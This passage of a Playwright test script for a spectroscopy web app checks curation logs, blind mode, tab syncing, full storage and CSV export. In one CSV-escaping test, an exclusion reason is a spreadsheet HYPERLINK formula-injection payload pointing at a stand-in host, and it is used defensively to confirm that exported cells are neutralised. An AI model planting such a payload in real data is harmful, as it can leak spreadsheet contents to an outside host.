const widenedStatus = await openIn(rv, "widened.json", widened);
check(
  "review 3: a file that excludes C20 logs it, by opening, with testSeen, and in the blind-mode log",
  [
    (await rv.evaluate(() => globalThis.patworksPage.numbers())).excludedIds,
    (await curationLines(rv)).some((t) => /^C20 excluded \(“colleague's”\) by opening widened\.json, .*; test results had been seen$/.test(t)),
    (await blindLines(rv)).some((t) => /excluded C20 \(“colleague's”\) by opening widened\.json: sample excluded after test results were seen/.test(t)),
    /Opening it changed the curation, as logged: excluded C20\./.test(widenedStatus),
  ],
  [["C7", "C20"], true, true, true],
);
await rv.setInputFiles("#analysis-open", join(root, "tools/fixtures/page/beer-analysis-v1.json"));
await rv.waitForFunction(() => /^Opened beer-analysis-v1/.test(document.getElementById("file-status").textContent));
await idle(rv);
check(
  "review 3: a version-1 file that restores everything logs each restore, and in the blind-mode log",
  [
    (await rv.evaluate(() => globalThis.patworksPage.numbers())).excludedIds,
    (await curationLines(rv)).filter((t) => /^C(7|20) restored by opening beer-analysis-v1\.json/.test(t)).length,
    (await blindLines(rv)).filter((t) => /restored C(7|20) by opening beer-analysis-v1\.json: sample restored after test results were seen/.test(t)).length,
  ],
  [[], 2, 2],
);
// 10: ranges outside the spectra are ignored and named.
const offAxis = { ...JSON.parse(readFileSync(join(root, "tools/fixtures/page/beer-analysis-v1.json"), "utf8")), version: 2 };
offAxis.settings = { ...offAxis.settings, excludedRanges: [[3000, 4000]] };
const offAxisStatus = await openIn(rv, "outside-axis.json", offAxis);
check(
  "review 10: excluded ranges outside the spectra are ignored and named, never 'Variables excluded: .'",
  [/Variables excluded: \./.test(offAxisStatus), /Ignored as invalid: excludedRanges \(3000–4000: outside the spectra\)/.test(offAxisStatus), (await rv.evaluate(() => globalThis.patworksPage.state())).excludedRanges],
  [false, true, []],
);
await reviewContext.close();

// 4 and 8: two tabs of one browser.
const tabsContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const tabA = await tabsContext.newPage();
const tabB = await tabsContext.newPage();
for (const tab of [tabA, tabB]) tab.on("pageerror", (error) => errors.push(`tabs: ${error.message}`));
await ready(tabA, `${origin}/?blind=1&lv=4`);
await ready(tabB, `${origin}/?lv=4`);
check("review 4: tab B starts blind from storage", await tabB.textContent("#tile-rmsep"), "hidden");
await lockByTap(tabA);
await tapIn(tabB, "predicted", "cal", 6);
await tabB.locator("#exclude-sample").tap();
const storedTabs = await tabB.evaluate(() => {
  const record = JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4"));
  return { curation: { log: record.curation }, exposures: record };
});
check(
  "review 4: an exclusion in tab B after tab A unblinded counts as after seeing the test set, in both logs",
  [storedTabs.curation.log.find((e) => e.id === "C7")?.testSeen, storedTabs.exposures.exposures.map((e) => e.how).filter((how) => how !== "seen after locking")],
  [true, ["locked", "sample excluded after test results were seen"]],
);
await tabA.locator("#curation-form-panel summary").tap();
await tabA.selectOption("#exclude-id", "C12");
await tabA.locator("#exclude-id-button").tap();
await tabB.waitForFunction(() => /another tab/.test(document.getElementById("curation-status").textContent), null, { timeout: 10000 }).catch(() => {});
await idle(tabB);
check(
  "review 8: tab B follows tab A's exclusion of C12 at once, and says so",
  [(await tabB.evaluate(() => globalThis.patworksPage.numbers())).excludedIds, /changed in another tab/.test(await tabB.textContent("#curation-status"))],
  [["C7", "C12"], true],
);
await tabA.reload();
await tabA.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
await idle(tabA);
check("review 8: a reload of tab A keeps both tabs' exclusions (a replay of the log)", (await tabA.evaluate(() => globalThis.patworksPage.numbers())).excludedIds, ["C7", "C12"]);
await tabsContext.close();

// 5, 6, 11: a flat excluded spectrum, ids and reasons that look like formulas.
const flatContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const fl = await flatContext.newPage();
fl.on("pageerror", (error) => errors.push(`flat: ${error.message}`));
await ready(fl, `${origin}/?lv=4&pre=none`);
const [beerExample] = await Promise.all([fl.waitForEvent("download"), fl.locator("#script-example").tap()]);
const flatRows = (await readFile(await beerExample.path(), "utf8")).trim().split("\n").map((line) => line.split(","));
flatRows[3] = [flatRows[3][0], flatRows[3][1], flatRows[3][2], ...flatRows[3].slice(3).map(() => "0.5")]; // C3 flat
flatRows[5][0] = "+SUM(1,2)".replace(",", ";"); // C5 renamed: a formula-like id
const flatCsv = flatRows.map((cells) => cells.join(",")).join("\n");
await fl.setInputFiles("#spectra-open", { name: "flat.csv", mimeType: "text/csv", buffer: Buffer.from(flatCsv) });
await fl.waitForFunction(() => /^Opened flat\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
await idle(fl);
await fl.locator("#curation-form-panel summary").tap();
await fl.selectOption("#exclude-id", "C3");
await fl.fill("#exclude-id-reason", "flat spectrum");
await fl.locator("#exclude-id-button").tap();
await fl.selectOption("#exclude-id", "+SUM(1;2)");
await fl.fill("#exclude-id-reason", '=HYPERLINK("http://example.invalid/?d="&A2,"Details")');
await fl.locator("#exclude-id-button").tap();
await fl.selectOption("#pre-scatter", "snv");
const flatNumbers = await fl.evaluate(() => globalThis.patworksPage.numbers());
check("review 5: with SNV the flat excluded C3 has no prediction, the other excluded one has", [flatNumbers.excludedIds, Number.isNaN(flatNumbers.excludedPredictions[0]), Number.isFinite(flatNumbers.excludedPredictions[1])], [["C3", "+SUM(1;2)"], true, true]);
await fl.locator("#code-panel summary").tap();
await fl.locator("#code-run").tap();
await fl.waitForFunction(() => /results|failed/.test(document.getElementById("code-status").textContent));
check("review 5: Run it here agrees (C3 without a prediction on both sides)", /^Same results: \d+ cross-validation, 2 excluded/.test(await fl.textContent("#code-status")) ? true : await fl.textContent("#code-status"), true);
await fl.locator("#script-insert").tap();
await fl.fill("#script", (await fl.inputValue("#script")) + "\nprint(JSON.stringify(excludedPredictions.map((e) => [e.id, e.predicted, e.error ?? null])));");
await fl.locator("#script-run").tap();
await fl.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent), null, { timeout: 30000 });
const flatOut = JSON.parse((await fl.locator("#script-output pre").allTextContents()).slice(-1)[0]);
check(
  "review 5: the generated script runs and predicts the excluded samples one at a time, C3 with its error",
  [/^Done/.test(await fl.textContent("#script-status")), flatOut[0][0], flatOut[0][1], /^FLAT_SPECTRUM/.test(flatOut[0][2]), Math.abs(flatOut[1][1] - flatNumbers.excludedPredictions[1]) <= 1e-12],
  [true, "C3", null, true, true],
);
const flatSaved = await saveFrom(fl);
check("review 5: the saved file holds null for C3", flatSaved.results.excludedPredictions[0], null);
const flatReopen = await openIn(fl, "flat-analysis.json", flatSaved);
check("review 5: …and it verifies on reopen", /: all \d+ saved predictions match/.test(flatReopen) ? true : flatReopen, true);
await fl.locator("#export-panel summary").tap();
const flatExport = async (kind) => {
  const [file] = await Promise.all([fl.waitForEvent("download"), fl.locator(`button[data-export="${kind}"]`).tap()]);
  return readFile(await file.path(), "utf8");
};
const flatPredictions = parseCsv(await flatExport("predictions"));
const flatOutliers = parseCsv(await flatExport("outliers"));
const c3row = flatPredictions.records.find((r) => r.id === "C3");
const sumRow = flatPredictions.records.find((r) => r.id === "'+SUM(1;2)");
check(
  "review 11: a sample without T²/Q has empty flags, and says 'not predicted'",
  [c3row.prediction, c3row.t2, c3row.t2_beyond, c3row.q_beyond, flatOutliers.records.find((r) => r.id === "C3").beyond_limit],
  ["not predicted", "", "", "", ""],
);
check(
  "review 6: text cells that a spreadsheet would read as formulas start with an apostrophe; numbers stay numbers",
  [
    Boolean(sumRow), sumRow?.exclusion_reason, flatOutliers.records.some((r) => r.id === "'+SUM(1;2)"),
    flatPredictions.records.some((r) => Number(r.residual_pct_plato) < 0 && /^-\d/.test(r.residual_pct_plato)),
    flatPredictions.records.every((r) => !/^[=+@-]/.test(r.id) && !/^[=+@-]/.test(r.exclusion_reason)),
  ],
  [true, `'=HYPERLINK("http://example.invalid/?d="&A2,"Details")`, true, true, true],
);
await flatContext.close();

// 7, 13, 15, 16, 9: the panel's size and the keyboard.
for (const [label, options] of [["iPad portrait", { viewport: { width: 1024, height: 1366 }, deviceScaleFactor: 1, hasTouch: true }], ["phone", { ...devices["iPhone 13"] }]]) {
  const sizeContext = await browser.newContext(options);
  const sz = await sizeContext.newPage();
  sz.on("pageerror", (error) => errors.push(`size: ${error.message}`));
  await sz.goto(`${origin}/?lv=4`);
  await sz.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
  // 30 exclusions, one with an unbroken 200-character reason, and two ranges.
  await sz.evaluate(() => {
    const at = (k) => new Date(Date.UTC(2026, 0, 1, 0, 0, k)).toISOString();
    const log = Array.from({ length: 30 }, (_, k) => ({ at: at(k), action: "excluded", id: `C${k + 1}`, reason: k === 3 ? "x".repeat(200) : `reason ${k}`, testSeen: false }));
    log.push({ at: at(40), action: "variables excluded", range: [1380, 1520], reason: "", testSeen: false }, { at: at(41), action: "variables excluded", range: [1900, 1950], reason: "", testSeen: false });
    localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify({ v: 3, generation: 0, exposures: [], curation: log }));
  });
  await sz.reload();
  await sz.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
  await idle(sz);
  await sz.locator("#curation-log-panel summary").click();
  const box = await sz.evaluate(() => ({
    panel: document.getElementById("curation").getBoundingClientRect().height,
    excluded: globalThis.patworksPage.numbers().excludedIds.length,
    wide: document.documentElement.scrollWidth - window.innerWidth,
    restoreBesideId: [...document.querySelectorAll("#curation-list li")].slice(0, 5).every((li) => {
      const [id, , restore] = li.children;
      return Math.abs(id.getBoundingClientRect().top - restore.getBoundingClientRect().top) < 8;
    }),
    title: document.getElementById("curation-title").textContent,
  }));
  check(
    `review 7, 15, 16 (${label}): 30 exclusions keep the panel under 600 px (phone 800), Restore beside its id, no sideways scrolling with a 200-character reason, a visible 'Curation' heading`,
    [box.excluded, box.panel < (label === "phone" ? 800 : 600) ? true : box.panel, box.restoreBesideId, box.wide <= 0 ? true : box.wide, box.title],
    [30, true, true, true, "Curation"],
  );
  await sizeContext.close();
}
const keyContext = await browser.newContext({ viewport: { width: 1366, height: 1024 } });
const kb = await keyContext.newPage();
kb.on("pageerror", (error) => errors.push(`keyboard: ${error.message}`));
await ready(kb, `${origin}/?lv=4`);
const active = () => kb.evaluate(() => document.activeElement?.id || document.activeElement?.getAttribute("aria-label") || document.activeElement?.tagName);
const c12at = await targetOf(kb, "outliers", "cal", 11);
await kb.mouse.click(c12at.x, c12at.y);
await idle(kb);
await kb.focus("#exclude-reason");
await kb.keyboard.type("drift");
await kb.keyboard.press("Enter");
await idle(kb);
const afterExclude = await active();
await kb.focus("#restore-sample");
await kb.keyboard.press("Enter");
await idle(kb);
const afterRestore = await active();
await kb.focus("#exclude-reason");
await kb.keyboard.press("Enter");
await idle(kb);
await kb.locator('#curation-list button[aria-label="Restore C12 to the calibration"]').focus();
await kb.keyboard.press("Enter");
await idle(kb);
const afterListRestore = await active();
check("review 13: focus moves to the counterpart control after Exclude and Restore, never to <body>", [afterExclude, afterRestore, afterListRestore !== "BODY"], ["restore-sample", "exclude-reason", true]);
// 9 and 14: ranges typed in; a range that changes nothing is refused and not logged.
await kb.locator("#curation-form-panel summary").click();
const typeRange = async (from, to) => {
  await kb.fill("#range-from", String(from));
  await kb.fill("#range-to", String(to));
  await kb.press("#range-to", "Enter");
  await idle(kb);
  return [(await kb.evaluate(() => globalThis.patworksPage.state())).excludedRanges.length, await kb.locator("#curation-log li").count(), await kb.textContent("#curation-status")];
};
const logBefore = await kb.locator("#curation-log li").count();
const typed = await typeRange(1380, 1520);
const inside = await typeRange(1400, 1450);
await kb.click('button.preset[data-from="1100"]');
const outside = await typeRange(1500, 1600);
check(
  "review 9, 14: a typed range is excluded; one inside it, or outside the window, is refused, not logged and not refitted",
  [typed.slice(0, 2), inside.slice(0, 2), /already excluded; nothing changed/.test(inside[2]), outside.slice(0, 2), /lies outside the window; nothing was excluded/.test(outside[2])],
  [[1, logBefore + 1], [1, logBefore + 1], true, [1, logBefore + 1], true],
);
await keyContext.close();
check("review 12: the hint under Download every prediction names the new columns", /T² and Q with their limits/.test(readFileSync(join(web, "index.html"), "utf8").match(/id="csv-hint">([^<]*)</)[1]), true);
check("review 17: style.css has each export rule once", readFileSync(join(web, "style.css"), "utf8").match(/^\.export-list li /gm).length, 1);

// ------------------------------------------------------------------
// Second review of curation (each of these failed on 032ce25).
const r2Context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
const exclude2 = async (target, id, reason = "") => {
  if (!(await target.evaluate(() => document.getElementById("curation-form-panel").open))) await target.locator("#curation-form-panel summary").click();
  await target.selectOption("#exclude-id", id);
  await target.fill("#exclude-id-reason", reason);
  await target.locator("#exclude-id-button").click();
  await idle(target);
};
// The stored record of a study (both logs and the blind state), with `log` for its curation log.
const storedOf = (target, kind, studyKey = "beer") =>
  target.evaluate((s) => {
    const record = JSON.parse(localStorage.getItem(`patworks-online:${s}:logs:v4`) ?? "null");
    return record && { ...record, log: record.curation };
  }, studyKey);
// 1: a colleague's file for the same model does not stand in for this browser's own record.
const user = await r2Context.newPage();
user.on("pageerror", (error) => errors.push(`review2: ${error.message}`));
await ready(user, `${origin}/?blind=1&lv=4`);
await user.locator("#reveal").click();
const colleagueContext = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
const colleague = await colleagueContext.newPage();
await ready(colleague, `${origin}/?blind=1&lv=4`);
await colleague.locator("#reveal").click();
await colleague.selectOption("#lv", "7");
const colleagueFile = await saveFrom(colleague);
await colleagueContext.close();
await openIn(user, "colleague.json", colleagueFile);
const ownSeven = (await storedOf(user, "exposures")).exposures.filter((e) => !e.imported && /\b7 LV\b/.test(e.model));
check(
  "review2 1: opening a colleague's file that shows 7 LV is logged as this browser's own exposure, beside the colleague's copied entry",
  [await user.textContent("#tile-lv"), ownSeven.map((e) => e.how), (await storedOf(user, "exposures")).exposures.some((e) => e.imported === "colleague.json" && /7 LV/.test(e.model))],
  ["7", ["shown by opening a saved analysis"], true],
);
// 2: a full file does not block later files; a file too big is refused whole.
const noise = structuredClone(colleagueFile);
noise.curation = { log: Array.from({ length: 1000 }, (_, i) => ({ at: new Date(Date.UTC(2021, 0, 1) + i * 1000).toISOString(), action: "restored", id: "C1", reason: `n${i}`, testSeen: false })) };
noise.blind.exposures = Array.from({ length: 1000 }, (_, i) => ({ at: new Date(Date.UTC(2021, 0, 1) + i * 1000).toISOString(), how: "seen without locking", model: `noise ${i}`, key: `noise${i}` }));
check("review2 2: a file with 1000 entries per log opens", /^Opened noise\.json/.test(await openIn(user, "noise.json", noise)), true);
const genuineContext = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
const other = await genuineContext.newPage();
await ready(other, `${origin}/?blind=1&lv=4`);
await other.locator("#reveal").click();
await exclude2(other, "C7", "colleague, after the reveal");
const otherFile = await saveFrom(other);
await genuineContext.close();
await openIn(user, "after-noise.json", otherFile);
const storedAfter = { curation: (await storedOf(user, "curation")).log, exposures: (await storedOf(user, "exposures")).exposures };
check(
  "review2 2: …and a later genuine file's entries are still added in full (its lock, its exclusion with testSeen, its blind entry)",
  [
    storedAfter.curation.filter((e) => e.imported === "after-noise.json").map((e) => [e.id, e.testSeen]),
    storedAfter.exposures.filter((e) => e.imported === "after-noise.json").map((e) => e.how).sort(),
  ],
  [[["C7", true]], ["locked", "sample excluded after test results were seen", "seen after locking"]],
);
const saveAgain = await saveFrom(user);
check(
  "review2 2: saving again carries every imported entry",
  [saveAgain.curation.log.length >= 1001, saveAgain.blind.exposures.filter((e) => e.imported === "after-noise.json").length],
  [true, 3],
);
// 6: a file without a name is still marked as copied.
const unnamed = structuredClone(otherFile);
unnamed.curation.log = [{ at: new Date(Date.now() - 60000).toISOString(), action: "excluded", id: "C9", reason: "forged", testSeen: false }];
await user.setInputFiles("#analysis-open", { name: "", mimeType: "application/json", buffer: Buffer.from(JSON.stringify(unnamed)) });
await user.waitForFunction(() => /a file without a name|^Opened/.test(document.getElementById("file-status").textContent));
await idle(user);
const forgedC9 = (await storedOf(user, "curation")).log.find((e) => e.reason === "forged");
const replayTab = await r2Context.newPage();
await ready(replayTab, `${origin}/?lv=4`);
check(
  "review2 6: entries from a file without a name are marked as copied and change no exclusion",
  [forgedC9?.imported, (await replayTab.evaluate(() => globalThis.patworksPage.numbers())).excludedIds.includes("C9")],
  ["a file without a name", false],
);
await replayTab.close();
// 4: an overwrite from a stale write is repaired by the tabs that hold the entries.
const holder = await r2Context.newPage();
await ready(holder, `${origin}/?lv=4`);
const curationBefore = (await storedOf(user, "curation")).log;
const exposuresBefore = await storedOf(user, "exposures");
await user.evaluate(([c, x]) => {
  // A stale write from another tab: the newest entry of each log missing.
  localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify({ ...x, curation: c.slice(0, -1), exposures: x.exposures.slice(0, -1) }));
}, [curationBefore, exposuresBefore]);
await holder.waitForTimeout(800);
await user.waitForTimeout(400);
check(
  "review2 4: a write that lost entries is merged back by the tabs that hold them (union only)",
  [(await storedOf(holder, "curation")).log.length, (await storedOf(holder, "exposures")).exposures.length, (await storedOf(holder, "exposures")).revealed],
  [curationBefore.length, exposuresBefore.exposures.length, exposuresBefore.revealed],
);
await holder.close();
await r2Context.close();

// 5: exclusions replay in the order the decisions were made, whatever the clock does.
const clockContext = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
const ck = await clockContext.newPage();
ck.on("pageerror", (error) => errors.push(`clock: ${error.message}`));
await ready(ck, `${origin}/?lv=4`);
const now = Date.now();
await ck.clock.setSystemTime(now + 2 * 3600e3);
await exclude2(ck, "C7", "clock fast");
await ck.clock.setSystemTime(now);
await ck.locator('#curation-list button[data-key="restore:C7"]').click();
await idle(ck);
const freshTab = await clockContext.newPage();
await ready(freshTab, `${origin}/?lv=4`);
check("review2 5: a restore made after the clock went back still wins on replay", (await freshTab.evaluate(() => globalThis.patworksPage.numbers())).excludedIds, []);
await freshTab.close();
await ck.clock.setFixedTime(Date.now());
await exclude2(ck, "C8");
await ck.locator('#curation-list button[data-key="restore:C8"]').click();
await idle(ck);
await exclude2(ck, "C8");
const sameMs = await clockContext.newPage();
await ready(sameMs, `${origin}/?lv=4`);
check("review2 5: exclude, restore, exclude at one frozen instant replays as excluded", (await sameMs.evaluate(() => globalThis.patworksPage.numbers())).excludedIds, ["C8"]);
await clockContext.close();

// 3: storage full: said plainly, curation refused, nothing lost silently.
const fullContext = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
const fu = await fullContext.newPage();
fu.on("pageerror", (error) => errors.push(`storage full: ${error.message}`));
await ready(fu, `${origin}/?blind=1&lv=4`);
await fu.locator("#reveal").click();
await fu.evaluate(() => {
  const chunk = "x".repeat(100000);
  try { for (let n = 0; ; n++) localStorage.setItem(`junk${n}`, chunk); } catch {}
  try { for (let n = 0; ; n++) localStorage.setItem(`junks${n}`, "x".repeat(1000)); } catch {}
  try { for (let n = 0; ; n++) localStorage.setItem(`j${n}`, "x"); } catch {}
});
await exclude2(fu, "C7", "with storage full");
check(
  "review2 3: with storage full an exclusion is refused, and a warning says the record is only on the page and to Save analysis",
  [
    (await fu.evaluate(() => globalThis.patworksPage.numbers())).excludedIds,
    /C7 was not excluded: this browser's storage is full or unavailable/.test(await fu.textContent("#curation-status")),
    await fu.isVisible("#storage-warning"),
    /logs could not be stored\..*Nothing was lost: what could not be stored was refused/.test(await fu.textContent("#storage-warning")),
  ],
  [[], true, true, true],
);
await fu.selectOption("#lv", "6");
check("review2 3: a blind-mode entry that cannot be stored is kept on the page and named in the warning", [/6 LV.*seen after locking/.test((await blindLines(fu)).join("\n")), /only on this page, and a reload would lose them; Save analysis keeps them/.test(await fu.textContent("#storage-warning"))], [true, true]);
const fullSave = await saveFrom(fu);
check("review2 3: Save analysis still keeps that entry", fullSave.blind.exposures.some((e) => /6 LV/.test(e.model)), true);
await fu.evaluate(() => {
  for (const key of Object.keys(localStorage)) if (/^junk|^j\d/.test(key)) localStorage.removeItem(key);
});
await exclude2(fu, "C7", "with room again");
check(
  "review2 3: once there is room, the exclusion is stored with the earlier entries and the warning goes",
  [(await storedOf(fu, "curation"))?.log.map((e) => e.id), (await storedOf(fu, "exposures")).exposures.some((e) => /6 LV/.test(e.model)), await fu.isVisible("#storage-warning")],
  [["C7"], true, false],
);
await fullContext.close();

// 7, 8, 9, 10: a long id, hit targets, CSV escaping of signed numbers, the unit in the range fields' names.
const uiContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const ui = await uiContext.newPage();
ui.on("pageerror", (error) => errors.push(`ui: ${error.message}`));
await ready(ui, `${origin}/?lv=4`);
const [example2] = await Promise.all([ui.waitForEvent("download"), ui.locator("#script-example").tap()]);
const longRows = (await readFile(await example2.path(), "utf8")).trim().split("\n").map((line) => line.split(","));
longRows[1][0] = "Z".repeat(150);
longRows[2][0] = "-3";
longRows[3][0] = "-1+2";
longRows[4][0] = "+0.5";
longRows[5][0] = "'x";
await ui.setInputFiles("#spectra-open", { name: "long-ids.csv", mimeType: "text/csv", buffer: Buffer.from(longRows.map((cells) => cells.join(",")).join("\n")) });
await ui.waitForFunction(() => /^Opened long-ids\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
await idle(ui);
const pageWidth = () => ui.evaluate(() => document.documentElement.scrollWidth);
check("review2 7: a 150-character id does not widen the page (1080 px)", await pageWidth(), 1080);
await ui.locator("#curation-form-panel summary").tap();
for (const id of ["-3", "-1+2", "+0.5"]) {
  await ui.selectOption("#exclude-id", id);
  await ui.locator("#exclude-id-button").tap();
}
await ui.locator("#curation-log-panel summary").tap();
check("review2 7: …nor with the id list open, exclusions made and the outlier hint naming it", await pageWidth(), 1080);
const small2 = await ui.evaluate(() =>
  [...document.querySelectorAll("#curation button, #curation summary, #curation-form-panel summary, #curation-form-panel select, #curation-form-panel input, #curation-form-panel button, #curation-actions input, #curation-actions button")]
    .filter((el) => el.offsetParent)
    .map((el) => [el.id || el.dataset.key || el.textContent.trim().slice(0, 20), Math.round(el.getBoundingClientRect().height)])
    .filter(([, h]) => h < 44),
);
check("review2 8: every curation control is at least 44 px tall on an iPad", small2, []);
await ui.locator("#export-panel summary").tap();
const [signed2] = await Promise.all([ui.waitForEvent("download"), ui.locator('button[data-export="predictions"]').tap()]);
const signedIds = parseCsv(await readFile(await signed2.path(), "utf8")).records.map((r) => r.id).slice(0, 5);
check("review2 9: signed plain numbers stay as they are, a signed expression gets the apostrophe (an apostrophe one more)", signedIds, ["Z".repeat(150), "-3", "'-1+2", "+0.5", "''x"]);
const undo = (cell) => (/^'[=+\-@\t\r']/.test(cell) ? cell.slice(1) : cell);
check("review3 F: removing the first apostrophe before those characters gives every id back", signedIds.map(undo), ["Z".repeat(150), "-3", "-1+2", "+0.5", "'x"]);
check("review2 9: the README documents it", /`-3` and `\+0\.5` are written as they are/.test(readFileSync(join(root, "README.md"), "utf8")), true);
await uiContext.close();
const unitContext = await browser.newContext();
const un = await unitContext.newPage();
await ready(un, `${origin}/?lv=4`);
check("review2 10: the range fields' accessible names carry the unit", [await un.getAttribute("#range-from", "aria-label"), await un.getAttribute("#range-to", "aria-label")], ["Exclude variables from (nm)", "Exclude variables to (nm)"]);
await unitContext.close();

// ------------------------------------------------------------------
// Third review of curation (each of these failed on 59d638d).
/** Fill this origin's storage, then free about `room` characters. */
const fillStorage = (target, room = 0) =>
  target.evaluate((room) => {
    let n = 0;
    for (const size of [1000000, 100000, 10000, 1000, 100, 10, 1]) {
      const chunk = "x".repeat(size);
      try {
        for (;;) localStorage.setItem(`junk${n++}`, chunk);
      } catch {}
    }
    if (room) {
      for (let i = 0; i < n; i++) {
        const value = localStorage.getItem(`junk${i}`);
        if (value && value.length >= room + 10) {
          localStorage.setItem(`junk${i}`, value.slice(room));
          break;
        }
      }
    }
  }, room);
const freeStorage = (target) => target.evaluate(() => Object.keys(localStorage).filter((k) => k.startsWith("junk")).forEach((k) => localStorage.removeItem(k)));
const storedV2 = storedOf;
const excludedNow = (target) => target.evaluate(() => globalThis.patworksPage.numbers().excludedIds);

// A: a refused decision is kept nowhere: it does not come back when another tab writes.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tabOne = await context.newPage();
  const tabTwo = await context.newPage();
  for (const tab of [tabOne, tabTwo]) tab.on("pageerror", (error) => errors.push(`review3 A: ${error.message}`));
  await ready(tabOne, `${origin}/?lv=4`);
  await ready(tabTwo, `${origin}/?lv=4`);
  await fillStorage(tabOne);
  await exclude2(tabOne, "C7", "r".repeat(200));
  const refused = /C7 was not excluded/.test(await tabOne.textContent("#curation-status"));
  await fillStorage(tabTwo, 1000);
  await exclude2(tabTwo, "C9");
  await tabOne.waitForTimeout(1500);
  await idle(tabOne);
  check(
    "review3 A: an exclusion refused for want of storage stays refused when another tab writes",
    [refused, await excludedNow(tabOne), (await storedV2(tabOne, "curation")).log.map((e) => e.id), (await curationLines(tabOne)).some((t) => /^C7 excluded/.test(t))],
    [true, ["C9"], ["C9"], false],
  );
  await freeStorage(tabOne);
  await context.close();
}
// A, G: room for the curation entry but not the blind-mode entry: neither is kept.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  tab.on("pageerror", (error) => errors.push(`review3 A2: ${error.message}`));
  await ready(tab, `${origin}/?lv=4&blind=1`);
  await tab.locator("#reveal").click();
  await fillStorage(tab, 200);
  await exclude2(tab, "C7");
  check(
    "review3 A, G: after the reveal, with room for the curation entry only, the exclusion is refused and neither log keeps it",
    [
      await excludedNow(tab),
      /C7 was not excluded/.test(await tab.textContent("#curation-status")),
      ((await storedV2(tab, "curation"))?.log ?? []).length,
      (await storedV2(tab, "exposures")).exposures.map((e) => e.how),
      /exclusions and restores, and opening a saved analysis that would change the curation or add to the logs, are refused/.test(await tab.textContent("#storage-warning")),
    ],
    [[], true, 0, ["locked"], true],
  );
  // G: a curated file is not applied while storage is full.
  await freeStorage(tab);
  await exclude2(tab, "C11", "for the file");
  const curatedFile = await saveFrom(tab);
  await tab.locator('#curation-list button[data-key="restore:C11"]').click();
  await idle(tab);
  await fillStorage(tab);
  const fullOpen = await openIn(tab, "curated.json", curatedFile);
  check(
    "review3 G: with storage full, a saved analysis that would change the curation is not opened; nothing changes",
    [/^curated\.json (\([\d.]+ [kM]B\) )?was not opened: (this browser's storage is full|its log entries would need [\d.]+ [kM]B more of this browser's storage for this site)/.test(fullOpen), await excludedNow(tab), await tab.textContent("#tile-lv")],
    [true, [], "4"],
  );
  await freeStorage(tab);
  await context.close();
}
// B: a long genuine session's file opens anywhere; so does a colleague's with a fast clock.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  tab.on("pageerror", (error) => errors.push(`review3 B: ${error.message}`));
  await ready(tab, `${origin}/?lv=4&blind=1`);
  await tab.locator("#reveal").click();
  await exclude2(tab, "C7", "long session");
  const long = await saveFrom(tab);
  const otherDevice = "ab".repeat(16);
  long.blind.exposures = [
    ...long.blind.exposures.map((e) => ({ ...e, device: otherDevice })),
    ...Array.from({ length: 1003 }, (_, i) => ({ at: new Date(Date.now() - 3600e3 + i).toISOString(), seq: Date.now() - 3600e3 + i, device: otherDevice, how: "seen after locking", model: `model ${i}`, key: `key${i}` })),
  ];
  long.curation.log = long.curation.log.map((e) => ({ ...e, device: otherDevice }));
  const fast = structuredClone(long);
  const ahead = (iso) => new Date(Date.parse(iso) + 48 * 3600e3).toISOString();
  fast.blind.exposures = fast.blind.exposures.map((e) => ({ ...e, at: ahead(e.at) }));
  fast.curation.log = fast.curation.log.map((e) => ({ ...e, at: ahead(e.at) }));
  const fresh = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const other = await fresh.newPage();
  await ready(other, `${origin}/?lv=4`);
  const longStatus = await openIn(other, "long.json", long);
  check(
    "review3 B: a file whose blind-mode log has more than 1000 entries opens, and every entry is taken",
    [/^Opened long\.json/.test(longStatus), (await storedV2(other, "exposures")).exposures.filter((e) => e.imported === "long.json").length >= 1003, await excludedNow(other)],
    [true, true, ["C7"]],
  );
  const fastContext = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const third = await fastContext.newPage();
  await ready(third, `${origin}/?lv=4`);
  const fastStatus = await openIn(third, "fast-clock.json", fast);
  check(
    "review3 B: a colleague's file from a clock two days fast opens, its entries marked as dated ahead",
    [/^Opened fast-clock\.json/.test(fastStatus), await excludedNow(third), (await curationLines(third)).some((t) => /dated ahead of this device's clock/.test(t))],
    [true, ["C7"], true],
  );
  await fastContext.close();
  await fresh.close();
  await context.close();
}
// C: a tab of an earlier version writing the old key loses nothing; an old log moves over.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  tab.on("pageerror", (error) => errors.push(`review3 C: ${error.message}`));
  await ready(tab, `${origin}/?lv=4&blind=1`);
  await tab.locator("#reveal").click();
  await exclude2(tab, "C7", "new page");
  const before = (await storedV2(tab, "exposures")).exposures;
  const oldTab = await context.newPage();
  await oldTab.goto(`${origin}/sw.js`); // any page of the origin: it writes as an old tab would
  await oldTab.evaluate((entries) => {
    const old = entries.filter((e) => e.how === "locked").map(({ at, how, model, key }) => ({ at, how, model, key }));
    old.push({ at: new Date().toISOString(), how: "seen after locking", model: "written by an old tab", key: "old|tab" });
    localStorage.setItem("patworks-online:beer:exposures", JSON.stringify({ audit: true, blind: true, revealed: true, exposures: old }));
  }, before);
  await tab.waitForTimeout(800);
  const after = (await storedV2(tab, "exposures")).exposures;
  check(
